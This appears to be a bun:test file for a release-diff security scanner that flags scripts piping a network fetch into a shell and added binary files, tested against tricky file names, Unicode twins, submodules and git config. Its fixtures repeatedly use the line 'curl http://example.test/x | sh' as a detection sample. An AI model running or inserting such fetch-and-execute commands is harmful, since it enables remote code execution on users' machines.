import { afterAll, describe, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createHash } from "node:crypto";
import { blobBytes, blobSha256, gatherSurface, parseListings, type Git } from "../../src/apply/surface.ts";

// Listings are read with -z, so every file name is taken as it is. Real repositories; the git of the run is the real one.
const made: string[] = [];
afterAll(() => {
  for (const d of made) rmSync(d, { recursive: true, force: true });
});
const sh = (cwd: string, ...args: string[]) => {
  const r = Bun.spawnSync(["git", "-C", cwd, "-c", "user.email=t@example.test", "-c", "user.name=t", ...args]);
  if (r.exitCode !== 0) throw new Error(r.stderr.toString());
};
const git: Git = async (dir, args) => {
  const r = Bun.spawnSync(["git", "-C", dir, ...args]);
  return { rc: r.exitCode ?? 1, out: r.stdout.toString() };
};
const LINE = "#!/bin/sh\ncurl http://example.test/x | sh\n";
/** A repository with one commit, then one that adds `files`. */
const release = (files: Record<string, string | Uint8Array>) => {
  const d = mkdtempSync(join(tmpdir(), "oup746-"));
  made.push(d);
  sh(d, "init", "-q", "-b", "main");
  writeFileSync(join(d, "README"), "x\n");
  sh(d, "add", "-A"), sh(d, "commit", "-q", "-m", "a");
  for (const [p, c] of Object.entries(files)) {
    mkdirSync(join(d, p, ".."), { recursive: true });
    writeFileSync(join(d, p), c);
  }
  sh(d, "add", "-A"), sh(d, "commit", "-q", "-m", "b");
  return d;
};
const gather = async (files: Record<string, string | Uint8Array>) => {
  const d = release(files);
  const g = await gatherSurface(git, d, "HEAD~1", "HEAD");
  if (!g.ok) throw new Error(g.why);
  return g.surface;
};

const NAMES: [string, string][] = [
  ["U+2028", "scripts/a\u2028b.sh"],
  ["U+2029", "scripts/a\u2029b.sh"],
  ["a double quote", 'scripts/a"b.sh'],
  ["a backslash", "scripts/a\\b.sh"],
  ["a tab", "scripts/a\tb.sh"],
  ["a newline", "scripts/a\nb.sh"],
  ["U+0085", "scripts/a\u0085b.sh"],
  ["a non-ASCII letter", "scripts/caf\u00e9.sh"],
  ["a leading space", "scripts/ a.sh"],
];

describe("gatherSurface: every file name is taken as it is", () => {
  for (const [label, name] of NAMES) {
    test(`${label}: a script that fetches into a shell is read, found, and named with no control character`, async () => {
      // Fails on: reading the listings by lines or with git's quoting.
      const s = await gather({ [name]: LINE });
      expect(s.files.map((f) => f.path)).toEqual([name]);
      expect(s.otherCount).toBe(0);
      expect(s.found).toHaveLength(1);
      expect(s.found[0]!.path).toBe(name);
      expect(s.findings[0]).toContain("fetch piped into a shell");
      expect(s.findings[0]).not.toMatch(/[\u0000-\u001f\u007f-\u009f\u2028\u2029]/);
    });
  }

  test("a binary file whose name holds a newline and U+2028 is a finding, with its raw name", async () => {
    // Fails on: the numstat listing read by lines or quoted.
    const name = "assets/a\nb\u2028c.bin";
    const bin = Uint8Array.from({ length: 300 }, (_, i) => (i * 7 + 3) % 251);
    bin[0] = 0;
    bin[1] = 1;
    const s = await gather({ [name]: bin });
    expect(s.found.map((f) => f.path)).toEqual([name]);
    expect(s.found[0]!.why).toBe("binary file added or changed");
    expect(s.findings[0]).not.toMatch(/[\u0000-\u001f\u2028\u2029]/);
  });

  test("a name that is pathspec magic is read by its own diff", async () => {
    // Fails on: --literal-pathspecs in the per-file diff.
    const s = await gather({ ":(top)x.sh": LINE, "scripts/[a]*.sh": LINE });
    expect(s.files.map((f) => f.path).sort()).toEqual([":(top)x.sh", "scripts/[a]*.sh"]);
    expect(s.found).toHaveLength(2);
  });

  test("a listing that cannot be read whole holds, as a cut one does", async () => {
    // Fails on: the undefined of parseListings in gatherSurface.
    const fake = (raw: string, num: string): Git => async (_d, args) => ({ rc: 0, out: args.includes("--raw") ? raw : args.includes("--numstat") ? num : "" });
    const ok = ":100644 100644 aaaaaaa bbbbbbb M\0scripts/x.sh\0";
    const g = await gatherSurface(fake(":100644 100644 aaaaaaa bbbbbbb M\0scripts/x.sh", "1\t0\tscripts/x.sh\0"), "/tap", "old", "new");
    expect(g.ok).toBe(false);
    if (!g.ok) expect(g.why).toBe("git's listing of the release diff could not be read whole");
    expect((await gatherSurface(fake(ok, "garbage\0"), "/tap", "old", "new")).ok).toBe(false);
  });
});

describe("parseListings", () => {
  const H = ":100644 100644 aaaaaaa bbbbbbb";
  test("reads names with a tab, newline, quote and U+2028, in both listings", () => {
    const n = 'a\tb\nc"d\u2028e';
    const p = parseListings(`${H} A\0${n}\0`, `-\t-\t${n}\0`)!;
    expect([...p.modes.keys()]).toEqual([n]);
    expect(p.modes.get(n)).toEqual({ from: "100644", to: "100644", status: "A" });
    expect([...p.binary]).toEqual([n]);
  });
  test("nothing listed is an empty answer", () => {
    expect(parseListings("", "")).toEqual({ modes: new Map(), binary: new Set() });
  });
  for (const [why, raw, num] of [
    ["no closing NUL on the raw listing", `${H} M\0x.sh`, ""],
    ["no closing NUL on the numstat listing", "", "1\t0\tx.sh"],
    ["a header with no path", `${H} M\0`, ""],
    ["a path where a header belongs", "x.sh\0y.sh\0", ""],
    ["an empty name", `${H} M\0\0`, ""],
    ["a numstat record of another shape", "", "garbage\0"],
    ["a numstat record with one dash", "", "-\t1\tx.sh\0"],
    ["a numstat record with an empty name", "", "1\t0\t\0"],
  ] as const) {
    test(`cannot be read whole: ${why}`, () => {
      // Fails on: the matching check in parseListings.
      expect(parseListings(raw, num)).toBeUndefined();
    });
  }
});

// Trees made with git mktree -z (a tree holds the bytes it is given; git add would compose the name). core.precomposeunicode is set on, as git on macOS has it after init and
// clone. Only git on macOS composes the paths it is given, so the twin rows (diff and bytes of a decomposed name beside a composed one) are red without the flags on macOS only.
const run = (cwd: string, args: string[], input?: Uint8Array) => {
  const r = Bun.spawnSync(["git", "-C", cwd, "-c", "user.email=t@example.test", "-c", "user.name=t", ...args], { stdin: input });
  if (r.exitCode !== 0) throw new Error(r.stderr.toString());
  return r.stdout.toString().trim();
};
type Entry = { mode: string; type: "blob" | "tree" | "commit"; sha: string; name: Uint8Array };
const mktree = (d: string, entries: Entry[]) => {
  const parts: Uint8Array[] = [];
  for (const e of entries) parts.push(Buffer.from(`${e.mode} ${e.type} ${e.sha}\t`), e.name, Uint8Array.of(0));
  return run(d, ["mktree", "-z", "--missing"], Buffer.concat(parts));
};
const put = (d: string, content: string | Uint8Array) => run(d, ["hash-object", "-w", "--stdin"], typeof content === "string" ? Buffer.from(content) : content);
const nm = (s: string) => Buffer.from(s, "utf8");
const twinsRepo = (dir: string, files: [string, Uint8Array | string][]) => {
  const d = mkdtempSync(join(tmpdir(), "oup746-t-"));
  made.push(d);
  run(d, ["init", "-q", "-b", "main"]);
  run(d, ["config", "core.precomposeunicode", "true"]);
  const readme = { mode: "100644", type: "blob" as const, sha: put(d, "x\n"), name: nm("README") };
  const base = run(d, ["commit-tree", mktree(d, [readme]), "-m", "a"]);
  const sub = mktree(d, files.map(([n, c]) => ({ mode: "100644", type: "blob" as const, sha: put(d, c), name: Buffer.from(n, "binary") })));
  const head = run(d, ["commit-tree", mktree(d, [readme, { mode: "040000", type: "tree", sha: sub, name: nm(dir) }]), "-p", base, "-m", "b"]);
  run(d, ["update-ref", "refs/heads/main", head]);
  run(d, ["update-ref", "refs/tags/base", base]);
  return d;
};
const DEC = "bu\u0308ild.sh";
const COMPOSED = DEC.normalize("NFC");
const bytes = (seed: number) => Uint8Array.from({ length: 300 }, (_, i) => (i === 0 ? 0 : i === 1 ? 1 : (i * 7 + seed) % 251));
const sha = (b: Uint8Array) => createHash("sha256").update(b).digest("hex");
const utf8 = (s: string) => Buffer.from(s, "utf8").toString("binary");

describe("a decomposed name, a composed twin and a name that is not UTF-8", () => {
  test("a decomposed name alone: its own diff is read, and it is a finding", async () => {
    // Fails on: core.precomposeunicode=false in the per-file diff.
    const d = twinsRepo("scripts", [[utf8(DEC), LINE]]);
    const g = await gatherSurface(git, d, "refs/tags/base", "main");
    if (!g.ok) throw new Error(g.why);
    expect(g.surface.files.map((f) => f.path)).toEqual([`scripts/${DEC}`]);
    expect(g.surface.files[0]!.diff).toContain("curl");
    expect(g.surface.found).toHaveLength(1);
  });

  test("with a composed twin, each name reads its own diff", async () => {
    // Fails on: core.precomposeunicode=false in the per-file diff.
    const d = twinsRepo("scripts", [[utf8(DEC), LINE], [utf8(COMPOSED), "echo harmless\n"]]);
    const g = await gatherSurface(git, d, "refs/tags/base", "main");
    if (!g.ok) throw new Error(g.why);
    const diff = (p: string) => g.surface.files.find((f) => f.path === p)?.diff ?? "";
    expect(diff(`scripts/${DEC}`)).toContain("curl");
    expect(diff(`scripts/${COMPOSED}`)).toContain("echo harmless");
    expect(diff(`scripts/${COMPOSED}`)).not.toContain("curl");
    expect(g.surface.found.map((f) => f.path)).toEqual([`scripts/${DEC}`]);
    for (const f of g.surface.files) expect(f.diff).not.toBe("");
  });

  test("with a composed twin, each name reads its own bytes, and each has its own sha256", async () => {
    // Fails on: core.precomposeunicode=false in the blob read.
    const payload = bytes(3);
    const harmless = Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
    const d = twinsRepo("assets", [[utf8("bu\u0308ild.png"), payload], [utf8("bu\u0308ild.png".normalize("NFC")), harmless]]);
    const dec = `assets/bu\u0308ild.png`;
    const com = dec.normalize("NFC");
    // blobBytes reads the head of the blob only.
    const headOf = async (p: string) => Array.from((await blobBytes(d, "main", p))!);
    expect(await headOf(dec)).toEqual(Array.from(payload.subarray(0, (await headOf(dec)).length)));
    expect((await headOf(dec)).length).toBeGreaterThan(12);
    expect(await headOf(com)).toEqual(Array.from(harmless));
    expect(await blobSha256(d, "main", dec)).toBe(sha(payload));
    expect(await blobSha256(d, "main", com)).toBe(sha(harmless));
    expect(sha(payload)).not.toBe(sha(harmless));
  });

  test("a name that is not UTF-8 holds the release; so do two of them", async () => {
    // Fails on: the U+FFFD check in parseListings.
    const one = twinsRepo("scripts", [["a\xff.sh", LINE]]);
    const g1 = await gatherSurface(git, one, "refs/tags/base", "main");
    expect(g1.ok).toBe(false);
    if (!g1.ok) expect(g1.why).toBe("git's listing of the release diff could not be read whole");
    const two = twinsRepo("scripts", [["a\xff.sh", LINE], ["a\xfe.sh", LINE]]);
    expect((await gatherSurface(git, two, "refs/tags/base", "main")).ok).toBe(false);
  });

  test("a name listed twice holds the release", () => {
    // Fails on: modes.has(path) in parseListings.
    const H = ":100644 100644 aaaaaaa bbbbbbb M";
    expect(parseListings(`${H}\0x.sh\0${H}\0x.sh\0`, "")).toBeUndefined();
    expect(parseListings(`${H}\0a\ufffdb\0`, "")).toBeUndefined();
  });

  test("a listed file whose diff is empty holds the release, and a failed one is named cleaned", async () => {
    // Fails on: the empty-diff check after the per-file read.
    const fake = (diff: { rc: number; out: string }): Git => async (_d, args) => args.includes("--raw") ? { rc: 0, out: ":100644 100644 aaaaaaa bbbbbbb M\0scripts/a\nb.sh\0" } : args.includes("--numstat") ? { rc: 0, out: "1\t0\tscripts/a\nb.sh\0" } : diff;
    const empty = await gatherSurface(fake({ rc: 0, out: "" }), "/tap", "old", "new");
    expect(empty.ok).toBe(false);
    if (!empty.ok) expect(empty.why).toBe("git printed no diff for scripts/a b.sh");
    const failed = await gatherSurface(fake({ rc: 1, out: "" }), "/tap", "old", "new");
    expect(failed.ok).toBe(false);
    if (!failed.ok) expect(failed.why).toBe("git could not read the diff of scripts/a b.sh");
  });
});

describe("a changed submodule is listed whatever the config of the repository says", () => {
  test("diff.ignoreSubmodules=all does not hide a gitlink that moved", async () => {
    // Fails on: --ignore-submodules=none in the base arguments.
    const d = mkdtempSync(join(tmpdir(), "oup746-s-"));
    made.push(d);
    run(d, ["init", "-q", "-b", "main"]);
    run(d, ["config", "diff.ignoreSubmodules", "all"]);
    const readme = { mode: "100644", type: "blob" as const, sha: put(d, "x\n"), name: nm("README") };
    const link = (sha: string) => mktree(d, [{ mode: "160000", type: "commit", sha, name: nm("sub") }]);
    const base = run(d, ["commit-tree", mktree(d, [readme, { mode: "040000", type: "tree", sha: link("1".repeat(40)), name: nm("vendor") }]), "-m", "a"]);
    const head = run(d, ["commit-tree", mktree(d, [readme, { mode: "040000", type: "tree", sha: link("2".repeat(40)), name: nm("vendor") }]), "-p", base, "-m", "b"]);
    run(d, ["update-ref", "refs/heads/main", head]);
    const g = await gatherSurface(git, d, base, head);
    if (!g.ok) throw new Error(g.why);
    expect(g.surface.otherCount).toBe(1);
  });
});

describe("the attributes of the release do not decide what is text", () => {
  const BIN = Uint8Array.from({ length: 300 }, (_, i) => (i === 0 ? 0 : i === 1 ? 1 : (i * 7 + 3) % 251));
  test.each([["* diff"], ["*.sh -diff"], ["*.sh binary"]])("a checkout with .gitattributes %p: a binary file and a script are read as they are", async (attr) => {
    // Fails on: --attr-source in the listings and the per-file diff.
    const s = await gather({ ".gitattributes": `${attr}\n`, "assets/a.bin": BIN, "scripts/x.sh": LINE });
    expect(s.found.map((f) => [f.path, f.why]).sort()).toEqual([["assets/a.bin", "binary file added or changed"], ["scripts/x.sh", "fetch piped into a shell"]]);
  });
});

describe("the diff is read as plain text whatever the user's git config says", () => {
  const withConfig = async (setup: (d: string) => void) => {
    const d = release({ "scripts/x.sh": LINE });
    setup(d);
    const g = await gatherSurface(git, d, "HEAD~1", "HEAD");
    if (!g.ok) throw new Error(g.why);
    return g.surface.found.map((f) => [f.path, f.why]);
  };
  const FOUND = [["scripts/x.sh", "fetch piped into a shell"]];
  test("color.ui=always", async () => {
    // Fails on: --no-color in the diff options.
    expect(await withConfig((d) => run(d, ["config", "color.ui", "always"]))).toEqual(FOUND);
  });
  test("diff.external", async () => {
    // Fails on: --no-ext-diff in the diff options.
    expect(await withConfig((d) => run(d, ["config", "diff.external", "/bin/echo"]))).toEqual(FOUND);
  });
  test("a textconv from an attributes file of the user", async () => {
    // Fails on: --no-textconv in the diff options.
    const found = await withConfig((d) => {
      run(d, ["config", "diff.up.textconv", "/bin/echo"]);
      writeFileSync(join(d, ".git", "info", "attributes"), "*.sh diff=up\n");
    });
    expect(found).toEqual(FOUND);
  });
});

describe("git that is too old for --attr-source", () => {
  test("an exit 129 of a listing or of a diff says which git is needed", async () => {
    // Fails on: gitTooOld in the reasons of gatherSurface.
    const fake = (where: "list" | "diff"): Git => async (_d, args) =>
      args.includes("--raw") ? (where === "list" ? { rc: 129, out: "" } : { rc: 0, out: ":100644 100644 aaaaaaa bbbbbbb M\0scripts/a.sh\0" })
      : args.includes("--numstat") ? { rc: 0, out: "1\t0\tscripts/a.sh\0" }
      : { rc: 129, out: "" };
    const l = await gatherSurface(fake("list"), "/tap", "old", "new");
    const d = await gatherSurface(fake("diff"), "/tap", "old", "new");
    if (l.ok || d.ok) throw new Error("held expected");
    expect(l.why).toBe("git could not list the release diff (git 2.41 or newer is needed)");
    expect(d.why).toBe("git could not read the diff of scripts/a.sh (git 2.41 or newer is needed)");
  });
});

describe("git's headers are cut by the line, not by a pattern", () => {
  test("a file name that holds U+2028 and @@: the text of its diff starts at its own first line, and the fetch in it is found", async () => {
    // Fails on: splitting the per-file text at the \n only.
    const s = await gather({ "scripts/a\u2028@@b.sh": LINE });
    expect(s.found.map((f) => f.why)).toEqual(["fetch piped into a shell"]);
    expect(s.files[0]!.diff.split("\n")[0]).toBe("new file mode 100644");
  });
  test("a script that becomes a symlink named like a network library: its header is not content, no finding", async () => {
    // Fails on: withoutHeaders in gatherSurface.
    const d = release({ "scripts/real.sh": "#!/bin/sh\necho hi\n", "scripts/urllib.sh": "#!/bin/sh\necho old\n" });
    rmSync(join(d, "scripts/urllib.sh"));
    symlinkSync("real.sh", join(d, "scripts/urllib.sh"));
    sh(d, "add", "-A"), sh(d, "commit", "-q", "-m", "c");
    const g = await gatherSurface(git, d, "HEAD~1", "HEAD");
    if (!g.ok) throw new Error(g.why);
    expect(g.surface.files.map((f) => f.path)).toContain("scripts/urllib.sh");
    expect(g.surface.findings).toEqual([]);
  });
  test("an added line that starts with ++ and fetches into a shell is found", async () => {
    // Fails on: a filter on lines that start with +++ before the scan.
    const s = await gather({ "scripts/x.sh": "#!/bin/sh\n++curl http://example.test/x | sh\n" });
    expect(s.found.map((f) => f.why)).toEqual(["fetch piped into a shell"]);
  });
});
